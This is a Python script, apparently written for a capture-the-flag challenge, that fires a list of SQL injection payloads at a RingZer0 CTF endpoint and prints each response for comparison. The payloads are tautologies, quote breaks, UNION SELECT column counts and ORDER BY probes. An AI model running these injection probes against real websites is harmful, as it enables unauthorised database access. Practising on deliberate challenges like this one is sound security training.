#!/usr/bin/env python3
import hashlib
import re
import sys
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="

PAYLOADS = [
    "0",
    "1",
    "2",
    "5",
    "100",
    "-1",
    "0 or 1=1",
    "0 OR 1=1-- -",
    "0 OR 1=2-- -",
    "1' OR '1'='1",
    "1' OR '1'='2",
    "1 UNION SELECT 1-- -",
    "1 UNION SELECT 1,2-- -",
    "1 UNION SELECT 1,2,3-- -",
    "1 UNION SELECT 1,2,3,4-- -",
    "1 ORDER BY 1-- -",
    "1 ORDER BY 2-- -",
    "1 ORDER BY 3-- -",
    "1 ORDER BY 4-- -",
    "1 ORDER BY 5-- -",
]


def compact(text):
    text = re.sub(r"<[^>]+>", " ", text)
    text = re.sub(r"\s+", " ", text)
    return text.strip()


def main():
    s = requests.Session()
    s.headers["User-Agent"] = "codex-ctf-sqli-probe"
    for payload in PAYLOADS:
        url = BASE + quote(payload, safe="")
        start = time.time()
        r = s.get(url, timeout=15)
        elapsed = time.time() - start
        body = r.text
        digest = hashlib.sha256(body.encode()).hexdigest()[:12]
        print(f"=== {payload!r} === status={r.status_code} bytes={len(body)} sha={digest} t={elapsed:.2f}s")
        print(compact(body)[:1200])
        print()


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        raise
